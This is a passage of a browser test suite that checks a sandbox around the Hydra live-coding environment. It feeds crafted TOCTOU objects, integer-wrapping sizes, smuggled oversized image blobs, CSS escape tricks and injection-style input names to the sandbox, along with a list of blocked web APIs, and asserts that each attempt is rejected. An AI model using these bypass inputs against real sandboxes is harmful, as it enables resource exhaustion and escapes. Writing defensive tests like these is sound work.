          if (!glTexWrapBlocked) throw new Error("WEBGL_TEX_INT32_WRAP_NOT_BLOCKED");
          gl.deleteTexture(tex2);
          const rb2 = gl.createRenderbuffer();
          gl.bindRenderbuffer(gl.RENDERBUFFER, rb2);
          const rbWObj = mkToctou(16, 8192);
          const rbHObj = mkToctou(16, 8192);
          gl.renderbufferStorage(gl.RENDERBUFFER, gl.RGBA4, rbWObj, rbHObj);
          if (gl.getRenderbufferParameter(gl.RENDERBUFFER, gl.RENDERBUFFER_WIDTH) !== 16) throw new Error("WEBGL_RB_TOCTOU_BYPASSED");
          let glRbWrapBlocked = false;
          try { gl.renderbufferStorage(gl.RENDERBUFFER, gl.RGBA4, -4294959104, -4294959104); } catch { glRbWrapBlocked = true; }
          if (!glRbWrapBlocked) throw new Error("WEBGL_RB_INT32_WRAP_NOT_BLOCKED");
          gl.deleteRenderbuffer(rb2);
          gl.bindBuffer(gl.ARRAY_BUFFER, buf);
          gl.bufferData(gl.ARRAY_BUFFER, 1024, gl.STATIC_DRAW);
          gl.deleteBuffer(buf);
        }
        // ImageData 3-arg height must only coerce once (no valueOf TOCTOU).
        let idToctouBlocked = false;
        try {
          let calls = 0;
          const shObj = { valueOf() { return ++calls === 1 ? 1 : 8192; } };
          const bad = new ImageData(new Uint8ClampedArray(4 * 8192), 1, shObj);
          if (bad.height > 4096) throw new Error("IMAGEDATA_HEIGHT_TOCTOU");
        } catch (e) {
          if (String(e).includes("IMAGEDATA_HEIGHT_TOCTOU")) throw e;
          idToctouBlocked = true;
        }
        if (!idToctouBlocked) throw new Error("IMAGEDATA_TOCTOU_NOT_REJECTED");
        // HTMLCanvasElement.prototype.transferControlToOffscreen transfers backing-store accounting exclusively to OffscreenCanvas:
        // resizing the returned OffscreenCanvas replaces (never double-charges) the single backing store, shrinking releases it,
        // and attempting to resize the transferred HTMLCanvasElement throws InvalidStateError without inflating the budget.
        const tcCanvas = document.createElement("canvas");
        tcCanvas.width = 4096;
        tcCanvas.height = 4096;
        const tcOff = tcCanvas.transferControlToOffscreen();
        if (tcOff.width !== 4096 || tcOff.height !== 4096) throw new Error("HYDRA_TCTO_DIMS_MISMATCH");
        let tcCanvasResizeBlocked = false;
        try { tcCanvas.width = 2048; } catch { tcCanvasResizeBlocked = true; }
        if (!tcCanvasResizeBlocked) throw new Error("HYDRA_TCTO_CANVAS_RESIZE_NOT_REJECTED");
        tcOff.width = 4096;
        tcOff.height = 4096;
        tcOff.width = 1;
        tcOff.height = 1;
        // HTMLCanvasElement.prototype.captureStream & newly blocked browser APIs must be disabled in Hydra.
        let csBlocked = false;
        try { probe.captureStream(); } catch { csBlocked = true; }
        if (!csBlocked) throw new Error("HYDRA_CAPTURESTREAM_NOT_BLOCKED");
        for (const k of ["WebSocketStream","WebTransport","EventSource","cookieStore","webkitRequestFileSystem","webkitResolveLocalFileSystemURL","FileSystemWritableFileStream","navigation","speechSynthesis","SpeechSynthesisUtterance","MediaStream","MediaStreamTrack","RTCDataChannel","EyeDropper","Serial","USB","HID","Bluetooth","BarcodeDetector","CompressionStream","DecompressionStream","FontFace"]) {
          if (typeof globalThis[k] !== "undefined") throw new Error("HYDRA_PASS16_GLOBAL_PRESENT:" + k);
        }
        let fontAddBlocked = false;
        try { document.fonts.add({}); } catch { fontAddBlocked = true; }
        if (!fontAddBlocked) throw new Error("HYDRA_FONTFACESET_ADD_NOT_BLOCKED");
        // WebGL unbound FBO deleteTexture / deleteRenderbuffer must NOT free VRAM budget while FBO still retains attachments.
        if (gl) {
          const retainedFbs = [];
          let fboTexRetainBlocked = false;
          try {
            for (let i = 0; i < 14; i++) {
              const fb = gl.createFramebuffer();
              gl.bindFramebuffer(gl.FRAMEBUFFER, fb);
              const t = gl.createTexture();
              gl.bindTexture(gl.TEXTURE_2D, t);
              gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
              gl.framebufferTexture2D(gl.FRAMEBUFFER, gl.COLOR_ATTACHMENT0, gl.TEXTURE_2D, t, 0);
              gl.bindFramebuffer(gl.FRAMEBUFFER, null);
              gl.bindTexture(gl.TEXTURE_2D, null);
              gl.deleteTexture(t);
              retainedFbs.push(fb);
            }
          } catch { fboTexRetainBlocked = true; }
          for (const fb of retainedFbs) gl.deleteFramebuffer(fb);
          if (!fboTexRetainBlocked || retainedFbs.length === 0) throw new Error("HYDRA_WEBGL_FBO_TEX_DELETE_BYPASS");
          // Deleting FBOs must release the retained VRAM budget so subsequent allocation succeeds with NO_ERROR.
          const postTex = gl.createTexture();
          gl.bindTexture(gl.TEXTURE_2D, postTex);
          gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 1024, 1024, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
          gl.deleteTexture(postTex);
          if (gl.getError() !== gl.NO_ERROR) throw new Error("HYDRA_WEBGL_SPURIOUS_GL_ERROR");
          // Failed framebufferTexture2D / framebufferRenderbuffer (invalid attachment enum, invalid rbTarget,
          // or cross-context texture) must NOT create phantom retainers, AND must preserve any pre-existing
          // pending gl.getError() flag untouched!
          const measureMax64MTextures = () => {
            const tmp = [];
            try {
              for (let i = 0; i < 16; i++) {
                const ct = gl.createTexture();
                if (!ct) break;
                gl.bindTexture(gl.TEXTURE_2D, ct);
                gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
                if (gl.getError() !== gl.NO_ERROR || gl.isContextLost()) {
                  gl.deleteTexture(ct);
                  break;
                }
                tmp.push(ct);
              }
            } catch {}
            if (gl.isContextLost()) throw new Error("HYDRA_WEBGL_CONTEXT_LOST_DURING_PROBE");
            for (const ct of tmp) gl.deleteTexture(ct);
            return tmp.length;
          };
          const baselineMax = measureMax64MTextures();
          if (baselineMax < 1) throw new Error("HYDRA_WEBGL_BASELINE_EMPTY");
          const fbFail = gl.createFramebuffer();
          const fbOther = gl.createFramebuffer();
          gl.bindFramebuffer(gl.FRAMEBUFFER, fbFail);
          // 1) Invalid attachment enum on framebufferTexture2D must preserve pre-existing INVALID_ENUM & not retain failTex.
          gl.enable(0x9999);
          const failTex = gl.createTexture();
          gl.bindTexture(gl.TEXTURE_2D, failTex);
          gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
          gl.framebufferTexture2D(gl.FRAMEBUFFER, 0x9999, gl.TEXTURE_2D, failTex, 0);
          if (gl.getError() !== gl.INVALID_ENUM) throw new Error("HYDRA_WEBGL_PREEXISTING_ERROR_CONSUMED");
          while (gl.getError() !== gl.NO_ERROR) {}
          // 2) Invalid renderbuffertarget on framebufferRenderbuffer must preserve pre-existing INVALID_ENUM & not retain failRb.
          gl.enable(0x9999);
          const failRb = gl.createRenderbuffer();
          gl.bindRenderbuffer(gl.RENDERBUFFER, failRb);
          gl.renderbufferStorage(gl.RENDERBUFFER, gl.RGBA4, 4096, 4096);
          gl.framebufferRenderbuffer(gl.FRAMEBUFFER, gl.COLOR_ATTACHMENT0, 0x9999, failRb);
          if (gl.getError() !== gl.INVALID_ENUM) throw new Error("HYDRA_WEBGL_RB_PREEXISTING_ERROR_CONSUMED");
          while (gl.getError() !== gl.NO_ERROR) {}
          // 3) Cross-context texture on framebufferTexture2D must fail without attaching or creating a phantom retainer.
          const otherCanvas = document.createElement("canvas");
          const otherGl = otherCanvas.getContext("webgl2") || otherCanvas.getContext("webgl");
          let foreignTex = null;
          if (otherGl) {
            foreignTex = otherGl.createTexture();
            otherGl.bindTexture(otherGl.TEXTURE_2D, foreignTex);
            otherGl.texImage2D(otherGl.TEXTURE_2D, 0, otherGl.RGBA, 4096, 4096, 0, otherGl.RGBA, otherGl.UNSIGNED_BYTE, null);
            gl.enable(0x9999);
            gl.framebufferTexture2D(gl.FRAMEBUFFER, gl.COLOR_ATTACHMENT0, gl.TEXTURE_2D, foreignTex, 0);
            if (gl.getError() !== gl.INVALID_ENUM) throw new Error("HYDRA_WEBGL_FOREIGN_ERROR_CONSUMED");
            while (gl.getError() !== gl.NO_ERROR) {}
          }
          // Switch to another FBO and delete all 3 resources: every byte must free immediately while fbFail lives!
          gl.bindFramebuffer(gl.FRAMEBUFFER, fbOther);
          gl.bindTexture(gl.TEXTURE_2D, null);
          gl.bindRenderbuffer(gl.RENDERBUFFER, null);
          gl.deleteTexture(failTex);
          gl.deleteRenderbuffer(failRb);
          if (otherGl && foreignTex) otherGl.deleteTexture(foreignTex);
          if (measureMax64MTextures() !== baselineMax) throw new Error("HYDRA_WEBGL_PHANTOM_RETAINER_LEAK");
          // 3b) Cross-context deleteTexture / deleteBuffer must NOT release VRAM accounting owned by gl.
          if (otherGl) {
            const ownTex = gl.createTexture();
            gl.bindTexture(gl.TEXTURE_2D, ownTex);
            gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
            const ownBuf1 = gl.createBuffer();
            const ownBuf2 = gl.createBuffer();
            gl.bindBuffer(gl.ARRAY_BUFFER, ownBuf1);
            gl.bufferData(gl.ARRAY_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
            gl.bindBuffer(gl.ARRAY_BUFFER, ownBuf2);
            gl.bufferData(gl.ARRAY_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
            gl.bindTexture(gl.TEXTURE_2D, null);
            gl.bindBuffer(gl.ARRAY_BUFFER, null);
            // Deleting gl's resources on otherGl is a GL INVALID_OPERATION no-op and must keep all 128 MiB accounted.
            otherGl.deleteTexture(ownTex);
            otherGl.deleteBuffer(ownBuf1);
            otherGl.deleteBuffer(ownBuf2);
            while (otherGl.getError() !== otherGl.NO_ERROR) {}
            if (measureMax64MTextures() !== baselineMax - 2) throw new Error("HYDRA_WEBGL_CROSS_CONTEXT_DELETE_BYPASS");
            gl.deleteTexture(ownTex);
            gl.deleteBuffer(ownBuf1);
            gl.deleteBuffer(ownBuf2);
            if (measureMax64MTextures() !== baselineMax) throw new Error("HYDRA_WEBGL_OWN_DELETE_RECOVERY_FAILED");
          }
          // 4) WebGL2 failed bindBufferBase / bindBufferRange on invalid TF index must preserve pre-existing
          // INVALID_ENUM and never create a phantom retainer on the active TransformFeedback.
          if (typeof WebGL2RenderingContext !== "undefined" && gl instanceof WebGL2RenderingContext) {
            const tfFail = gl.createTransformFeedback();
            const tfOther = gl.createTransformFeedback();
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfFail);
            const failTfBuf1 = gl.createBuffer();
            const failTfBuf2 = gl.createBuffer();
            gl.bindBuffer(gl.ARRAY_BUFFER, failTfBuf1);
            gl.bufferData(gl.ARRAY_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
            gl.bindBuffer(gl.ARRAY_BUFFER, failTfBuf2);
            gl.bufferData(gl.ARRAY_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
            gl.bindBuffer(gl.ARRAY_BUFFER, null);
            gl.enable(0x9999);
            gl.bindBufferBase(gl.TRANSFORM_FEEDBACK_BUFFER, 99999, failTfBuf1);
            if (gl.getError() !== gl.INVALID_ENUM) throw new Error("HYDRA_WEBGL_TF_PREEXISTING_ERROR_CONSUMED");
            while (gl.getError() !== gl.NO_ERROR) {}
            gl.enable(0x9999);
            gl.bindBufferRange(gl.TRANSFORM_FEEDBACK_BUFFER, 99998, failTfBuf2, 0, 1024);
            if (gl.getError() !== gl.INVALID_ENUM) throw new Error("HYDRA_WEBGL_TF_RANGE_ERROR_CONSUMED");
            while (gl.getError() !== gl.NO_ERROR) {}
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfOther);
            gl.deleteBuffer(failTfBuf1);
            gl.deleteBuffer(failTfBuf2);
            if (measureMax64MTextures() !== baselineMax) throw new Error("HYDRA_WEBGL_TF_PHANTOM_RETAINER_LEAK");
            // 4b) Calling deleteTransformFeedback on an active+paused unbound TransformFeedback fails with
            // INVALID_OPERATION and keeps its buffers alive in VRAM; budget must stay held until end+delete.
            const nl = String.fromCharCode(10);
            const vs = gl.createShader(gl.VERTEX_SHADER);
            gl.shaderSource(vs, ["#version 300 es", "out float v0;", "out float v1;", "void main(){v0=1.0;v1=2.0;gl_Position=vec4(0.0);}"].join(nl));
            gl.compileShader(vs);
            const fs = gl.createShader(gl.FRAGMENT_SHADER);
            gl.shaderSource(fs, ["#version 300 es", "precision mediump float;", "out vec4 o;", "void main(){o=vec4(1.0);}"].join(nl));
            gl.compileShader(fs);
            const prog = gl.createProgram();
            gl.attachShader(prog, vs);
            gl.attachShader(prog, fs);
            gl.transformFeedbackVaryings(prog, ["v0", "v1"], gl.SEPARATE_ATTRIBS);
            gl.linkProgram(prog);
            if (!gl.getProgramParameter(prog, gl.LINK_STATUS)) {
              throw new Error("HYDRA_WEBGL_TF_SHADER_LINK_FAILED:" + gl.getShaderInfoLog(vs) + "|" + gl.getShaderInfoLog(fs) + "|" + gl.getProgramInfoLog(prog));
            }
            {
              const prevProg = gl.getParameter(gl.CURRENT_PROGRAM);
              gl.useProgram(prog);
              const tfActive = gl.createTransformFeedback();
              const tfB0 = gl.createBuffer();
              const tfB1 = gl.createBuffer();
              gl.bindBuffer(gl.TRANSFORM_FEEDBACK_BUFFER, tfB0);
              gl.bufferData(gl.TRANSFORM_FEEDBACK_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
              gl.bindBuffer(gl.TRANSFORM_FEEDBACK_BUFFER, tfB1);
              gl.bufferData(gl.TRANSFORM_FEEDBACK_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
              gl.bindBuffer(gl.TRANSFORM_FEEDBACK_BUFFER, null);
              gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfActive);
              gl.bindBufferBase(gl.TRANSFORM_FEEDBACK_BUFFER, 0, tfB0);
              gl.bindBufferBase(gl.TRANSFORM_FEEDBACK_BUFFER, 1, tfB1);
              gl.enable(gl.RASTERIZER_DISCARD);
              gl.beginTransformFeedback(gl.POINTS);
              gl.pauseTransformFeedback();
              gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfOther);
              gl.deleteBuffer(tfB0);
              gl.deleteBuffer(tfB1);
              gl.deleteTransformFeedback(tfActive);
              while (gl.getError() !== gl.NO_ERROR) {}
              if (!gl.isTransformFeedback(tfActive)) throw new Error("HYDRA_WEBGL_ACTIVE_TF_UNEXPECTEDLY_DELETED");
              if (measureMax64MTextures() !== baselineMax - 1) throw new Error("HYDRA_WEBGL_ACTIVE_TF_DELETE_BYPASS");
              gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfActive);
              gl.resumeTransformFeedback();
              gl.endTransformFeedback();
              gl.disable(gl.RASTERIZER_DISCARD);
              gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);
              gl.deleteTransformFeedback(tfActive);
              gl.useProgram(prevProg);
              if (measureMax64MTextures() !== baselineMax) throw new Error("HYDRA_WEBGL_ACTIVE_TF_CLEANUP_FAILED");
            }
            gl.deleteProgram(prog);
            gl.deleteShader(vs);
            gl.deleteShader(fs);
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);
            gl.deleteTransformFeedback(tfFail);
            gl.deleteTransformFeedback(tfOther);
          }
          gl.bindFramebuffer(gl.FRAMEBUFFER, null);
          gl.deleteFramebuffer(fbFail);
          gl.deleteFramebuffer(fbOther);
        }
        for (const p of ["wakeLock","geolocation","vibrate","share","canShare","getBattery","keyboard","presentation","managed","xr"]) {
          if (navigator[p] !== undefined) throw new Error("HYDRA_PASS16_NAV_PRESENT:" + p);
        }
        osc(10).out();
      `,
      ).then(async (firstRes) => {
        if (!firstRes.ok) return firstRes;
        return evalSketch(
          2,
          `
          // setFunction must reject own/inherited synth & Hydra prototype names, invalid/oversized input names/types,
          // non-object inputs, and getter TOCTOU, while allowing valid custom functions.
          for (const badName of ["osc", "hush", "solid", "render", "setResolution", "toString", "hasOwnProperty", "tick", "out"]) {
            let rejected = false;
            try {
              setFunction({ name: badName, type: "src", inputs: [], glsl: "return vec4(1.0);" });
            } catch {
              rejected = true;
            }
            if (!rejected) throw new Error("HYDRA_SETFN_RESERVED_NOT_REJECTED:" + badName);
          }
          for (const badInputs of [
            [null],
            [["bad"]],
            [{ name: "a".repeat(200), type: "float", default: 0 }],
            [{ name: "x; void evil()", type: "float", default: 0 }],
            [{ name: "okName", type: "float; evil", default: 0 }],
            [{ name: "__proto__", type: "float", default: 0 }],
          ]) {
            let rejected = false;
            try {
              setFunction({ name: "badInputFn", type: "src", inputs: badInputs, glsl: "return vec4(1.0);" });
            } catch {
              rejected = true;
            }
            if (!rejected) throw new Error("HYDRA_SETFN_BAD_INPUT_NOT_REJECTED");
          }
          let toctouReads = 0;
          setFunction({
            get name() { return ++toctouReads === 1 ? "safeToctouFn" : "hush"; },
            type: "src",
            inputs: [],
            glsl: "return vec4(1.0);",
          });
          if (toctouReads !== 1) throw new Error("HYDRA_SETFN_TOCTOU_MULTI_READ:" + toctouReads);
          setFunction({
            name: "customSafeTint",
            type: "color",
            inputs: [{ name: "amount", type: "float", default: 0.5 }],
            glsl: "return vec4(_c0.rgb * amount, _c0.a);",
          });
          let initVideoBlocked = false;
          try { s0.initVideo("https://example.com/v.mp4"); } catch { initVideoBlocked = true; }
          if (!initVideoBlocked) throw new Error("HYDRA_INITVIDEO_NOT_BLOCKED");
          osc(10).customSafeTint(0.8).out();
          `,
        );
      });
    });
    const hydraFrame = page.frames().find((f) => f !== page.mainFrame());
    assert.ok(hydraFrame, "hydra iframe present");
    const hydraPass21Sandbox = await hydraFrame!.evaluate(() => {
      const g = globalThis as Record<string, unknown>;
      for (const name of ["webkitMediaStream", "MediaStreamTrackProcessor", "MediaStreamTrackGenerator", "FencedFrameConfig", "Fence", "fence", "Sanitizer"]) {
        if (typeof g[name] !== "undefined") return `HYDRA_P21_GLOBAL_PRESENT:${name}`;
      }
      let execCmdBlocked = false;
      try { document.execCommand("insertHTML", false, "<iframe></iframe>"); } catch { execCmdBlocked = true; }
      if (!execCmdBlocked || window.length !== 0 || document.querySelectorAll("iframe").length !== 0) return "HYDRA_EXECCOMMAND_NOT_BLOCKED";
      const p21Div = document.createElement("div") as unknown as Record<string, unknown>;
      for (const m of ["setHTML", "setHTMLUnsafe", "appendHTML", "appendHTMLUnsafe", "prependHTML", "prependHTMLUnsafe", "streamAppendHTML", "streamAppendHTMLUnsafe"]) {
        if (typeof p21Div[m] === "function") {
          let blocked = false;
          try { (p21Div[m] as (s: string) => unknown)("<iframe></iframe>"); } catch { blocked = true; }
          if (!blocked) return `HYDRA_HTML_METHOD_NOT_BLOCKED:${m}`;
        }
      }
      const docCtor = Document as unknown as Record<string, unknown>;
      if (typeof docCtor.parseHTML === "function") {
        let pHtmlBlocked = false;
        try { (docCtor.parseHTML as (s: string) => unknown)("<iframe></iframe>"); } catch { pHtmlBlocked = true; }
        if (!pHtmlBlocked) return "HYDRA_PARSEHTML_SANITIZED_NOT_BLOCKED";
      }
      if (typeof HTMLIFrameElement !== "undefined") {
        const sdDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, "srcdoc");
        if (sdDesc && sdDesc.set) {
          let sdBlocked = false;
          try { sdDesc.set.call({}, "<iframe></iframe>"); } catch { sdBlocked = true; }
          if (!sdBlocked) return "HYDRA_SRCDOC_SET_NOT_BLOCKED";
        }
      }
      if (typeof XMLHttpRequest !== "undefined" || typeof fetch !== "undefined") {
        return "HYDRA_NETWORK_API_PRESENT";
      }
      if (Object.isExtensible(Object.prototype) || Object.isExtensible(Set.prototype) || Object.isExtensible(Array.prototype)) {
        return "HYDRA_BUILTINS_NOT_SEALED";
      }
      let setMutated = false;
      try { (Set.prototype as unknown as Record<string, unknown>).has = () => true; setMutated = new Set().has("x"); } catch {}
      if (setMutated) return "HYDRA_SET_PROTO_MUTABLE";
      if (window.length !== 0 || document.querySelectorAll("iframe").length !== 0) return "HYDRA_CHILD_FRAME_LEAKED";
      return "ok";
    });
    assert.equal(hydraPass21Sandbox, "ok", `Hydra Pass 21 sandbox check failed: ${hydraPass21Sandbox}`);
    const bitmapCheck = await hydraFrame!.evaluate(async (stalledBase: string) => {
      const src = new Image();
      // 5000x128 (>4096 wide so unresized createImageBitmap is rejected, while 128 -> 4096 = 32x <= MAX_SVG_TRANSFORM_SCALE).
      src.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='5000' height='128'/%3E";
      await src.decode();
      const bm1 = await createImageBitmap(src, { resizeWidth: 65535, resizeHeight: 65535 });
      const r1 = { w: bm1.width, h: bm1.height };
      bm1.close();
      const bm2 = await createImageBitmap(src, 0, 0, 65535, 65535);
      const r2 = { w: bm2.width, h: bm2.height };
      bm2.close();
      const tall = document.createElement("canvas");
      tall.width = 1;
      tall.height = 4096;
      const bm3 = await createImageBitmap(tall, { resizeWidth: 4096 });
      const r3 = { w: bm3.width, h: bm3.height };
      bm3.close();
      const protoObj = Object.prototype as Record<string, unknown>;
      try {
        protoObj.resizeWidth = 65535;
      } catch {
        /* expected: Object.prototype is sealed in Hydra */
      }
      if (protoObj.resizeWidth !== undefined) {
        try { delete protoObj.resizeWidth; } catch { /* ignore */ }
        throw new Error("HYDRA_OBJECT_PROTO_POLLUTED");
      }
      const inheritedOpts = Object.create({ resizeWidth: 65535 }) as ImageBitmapOptions;
      const bm4 = await createImageBitmap(src, inheritedOpts);
      const r4 = { w: bm4.width, h: bm4.height };
      bm4.close();
      let unresizedBlocked = false;
      try {
        const bm = await createImageBitmap(src);
        bm.close();
      } catch {
        unresizedBlocked = true;
      }
      let emptyOptsBlocked = false;
      try {
        const bm = await createImageBitmap(src, {});
        bm.close();
      } catch {
        emptyOptsBlocked = true;
      }
      const smallCanvas = document.createElement("canvas");
      smallCanvas.width = 4;
      smallCanvas.height = 4;
      const blob = await new Promise<Blob>((ok, rej) => smallCanvas.toBlob((b) => (b ? ok(b) : rej(new Error("no blob"))), "image/png"));
      // Valid small raster PNG Blob now resolves real IHDR dimensions so plain, one-sided resize, and explicit resize all work cleanly & stay capped.
      const bmBlobPlain = await createImageBitmap(blob);
      const rBlobPlain = { w: bmBlobPlain.width, h: bmBlobPlain.height };
      bmBlobPlain.close();
      const bmBlobOneSided = await createImageBitmap(blob, { resizeWidth: 4096 });
      const rBlobOneSided = { w: bmBlobOneSided.width, h: bmBlobOneSided.height };
      bmBlobOneSided.close();
      const bmBlobExplicit = await createImageBitmap(blob, { resizeWidth: 16, resizeHeight: 16 });
      const rBlob = { w: bmBlobExplicit.width, h: bmBlobExplicit.height };
      bmBlobExplicit.close();
      // Oversized 16384x16384 PNG Blob (1 GiB RGBA uncompressed) must be rejected pre-decode across ALL createImageBitmap overloads AND HTMLImageElement.decode().
      const hugePngHdr = new Uint8Array(33);
      hugePngHdr.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
      new DataView(hugePngHdr.buffer).setUint32(16, 16384, false);
      new DataView(hugePngHdr.buffer).setUint32(20, 16384, false);
      const hugePngBlob = new Blob([hugePngHdr], { type: "image/png" });
      let hugePngPlainBlocked = false;
      try {
        const bm = await createImageBitmap(hugePngBlob);
        bm.close();
      } catch {
        hugePngPlainBlocked = true;
      }
      let hugePngCropBlocked = false;
      try {
        const bm = await createImageBitmap(hugePngBlob, 0, 0, 16, 16);
        bm.close();
      } catch {
        hugePngCropBlocked = true;
      }
      let hugePngResizeBlocked = false;
      try {
        const bm = await createImageBitmap(hugePngBlob, { resizeWidth: 16, resizeHeight: 16 });
        bm.close();
      } catch {
        hugePngResizeBlocked = true;
      }
      // Pass 21: URL.createObjectURL(hugePngBlob) and img.src = oversized data: URL must reject SYNCHRONOUSLY
      // BEFORE Blink can decode them via DOM <img> or CSS background-image (without calling .decode()).
      let hugePngDecodeBlobBlocked = false;
      try {
        const u = URL.createObjectURL(hugePngBlob);
        URL.revokeObjectURL(u);
      } catch (err) {
        hugePngDecodeBlobBlocked = /rasterization area|exceeds|blocked|rejected|unverified/i.test(String(err));
      }
      // Split-Blob smuggling, Blob.prototype.slice(), DataView-backed Blob, and part-mutation TOCTOU must all fail closed.
      let splitBlobBlocked = false;
      try {
        const splitBlob = new Blob([new Blob([hugePngHdr.slice(0, 16)]), new Blob([hugePngHdr.slice(16)])], { type: "image/png" });
        const u = URL.createObjectURL(splitBlob);
        URL.revokeObjectURL(u);
      } catch {
        splitBlobBlocked = true;
      }
      let slicedBlobBlocked = false;
      try {
        const padded = new Uint8Array(4 + hugePngHdr.length);
        padded.set(hugePngHdr, 4);
        const sliced = new Blob([padded]).slice(4);
        const u = URL.createObjectURL(sliced);
        URL.revokeObjectURL(u);
      } catch {
        slicedBlobBlocked = true;
      }
      let dvBlobBlocked = false;
      try {
        const dvBlob = new Blob([new DataView(hugePngHdr.buffer)], { type: "image/png" });
        const u = URL.createObjectURL(dvBlob);
        URL.revokeObjectURL(u);
      } catch {
        dvBlobBlocked = true;
      }
      let partMutateToctouBlocked = false;
      try {
        const mutBuf = new Uint8Array(hugePngHdr.length);
        const mutBlob = new Blob([
          mutBuf,
          {
            toString() {
              mutBuf.set(hugePngHdr);
              return "";
            },
          } as unknown as string,
        ]);
        const u = URL.createObjectURL(mutBlob);
        URL.revokeObjectURL(u);
      } catch {
        partMutateToctouBlocked = true;
      }
      let hugePngDecodeDataBlocked = false;
      const hugePngDataImg = new Image();
      let pngBin = "";
      for (let i = 0; i < hugePngHdr.length; i++) pngBin += String.fromCharCode(hugePngHdr[i]);
      const hugePngDataUrl = `data:image/png;base64,${btoa(pngBin)}`;
      try {
        hugePngDataImg.src = hugePngDataUrl;
      } catch (err) {
        hugePngDecodeDataBlocked = /rasterization area|exceeds/i.test(String(err));
      }
      // CSS image sinks (style.backgroundImage, setProperty, cssText, CSSStyleSheet.replaceSync, <style> textContent & appendChild,
      // CharacterData.data, img.srcset, source.srcset, SVGImageElement.href.baseVal, and CSS backslash escape \64 ata:) must all reject oversized PNG data: URLs.
      let cssBgBlocked = false;
      let cssSetPropBlocked = false;
      let cssTextBlocked = false;
      let cssEscapeBlocked = false;
      let cssSheetBlocked = false;
      let styleElBlocked = false;
      let styleAppendBlocked = false;
      let srcsetDataBlocked = false;
      let sourceSrcsetBlocked = false;
      let svgBaseValBlocked = false;
      const cssDiv = document.createElement("div");
      try { cssDiv.style.backgroundImage = `url(${hugePngDataUrl})`; } catch { cssBgBlocked = true; }
      try { cssDiv.style.setProperty("background-image", `url(${hugePngDataUrl})`); } catch { cssSetPropBlocked = true; }
      try { cssDiv.style.cssText = `background-image: url(${hugePngDataUrl})`; } catch { cssTextBlocked = true; }
      try { cssDiv.style.backgroundImage = `url("\\64 ata:image/png;base64,${btoa(pngBin)}")`; } catch { cssEscapeBlocked = true; }
      try {
        const sheet = new CSSStyleSheet();
        sheet.replaceSync(`body { background-image: url(${hugePngDataUrl}); }`);
      } catch {
        cssSheetBlocked = true;
      }
      const stEl = document.createElement("style");
      try { stEl.textContent = `body { background: url(${hugePngDataUrl}); }`; } catch { styleElBlocked = true; }
      try { stEl.appendChild(document.createTextNode(`body { background: url(${hugePngDataUrl}); }`)); } catch { styleAppendBlocked = true; }
      let styleInnerTextBlocked = false;
      try { stEl.innerText = `body { background: url(${hugePngDataUrl}); }`; } catch { styleInnerTextBlocked = true; }
      // Sibling insertion (`style.after(...)` / `style.before(...)`) must NOT combine with partial `<style>` content,
      // while replacing/modifying children inside `<style>` validates the resulting CSS text accurately.
      let styleSiblingAllowed = false;
      let styleChildAfterBlocked = false;
      let styleReplaceSafeAllowed = false;
      let styleNestedSpanBlocked = false;
      let styleInsertAdjTextBlocked = false;
      let styleDeleteDataBlocked = false;
      {
        const hostDiv = document.createElement("div");
        const partialSt = document.createElement("style");
        const partNode = document.createTextNode("body { background: url(dat");
        partialSt.appendChild(partNode);
        hostDiv.appendChild(partialSt);
        const hugeSuffix = `a:image/png;base64,${btoa(pngBin)}); }`;
        try {
          partialSt.after(hugeSuffix);
          styleSiblingAllowed = true;
        } catch {
          styleSiblingAllowed = false;
        }
        try {
          partNode.after(hugeSuffix);
        } catch {
          styleChildAfterBlocked = true;
        }
        try {
          // Replacing `partNode` ("...url(dat") with `hugeSuffix` ("a:image/png;...") removes "dat"
          // so the resulting style text has no `data:` URL and must succeed without false concatenation!
          partialSt.replaceChild(document.createTextNode(hugeSuffix), partNode);
          styleReplaceSafeAllowed = true;
        } catch {
          styleReplaceSafeAllowed = false;
        }
        // Nested descendant inside <style> (`style -> span -> text`) must validate containing <style> CSS.
        const nestedSt = document.createElement("style");
        const nestedSpan = document.createElement("span");
        nestedSt.appendChild(nestedSpan);
        try {
          nestedSpan.appendChild(document.createTextNode(`body { background: url(${hugePngDataUrl}); }`));
        } catch {
          styleNestedSpanBlocked = true;
        }
        // Element.prototype.insertAdjacentText into <style> (or nested child) must reject oversized data: URLs.
        const adjSt = document.createElement("style");
        try {
          adjSt.insertAdjacentText("beforeend", `body { background: url(${hugePngDataUrl}); }`);
        } catch {
          styleInsertAdjTextBlocked = true;
        }
        // CharacterData.prototype.deleteData merging split "dat"+"XXX"+"a:..." inside <style> must reject.
        const delSt = document.createElement("style");
        const delTxt = document.createTextNode(`body { background: url(datXXXa:image/png;base64,${btoa(pngBin)}); }`);
        delSt.appendChild(delTxt);
        try {
          delTxt.deleteData(26, 3);
        } catch {
          styleDeleteDataBlocked = true;
        }
      }
      const ssImg = new Image();
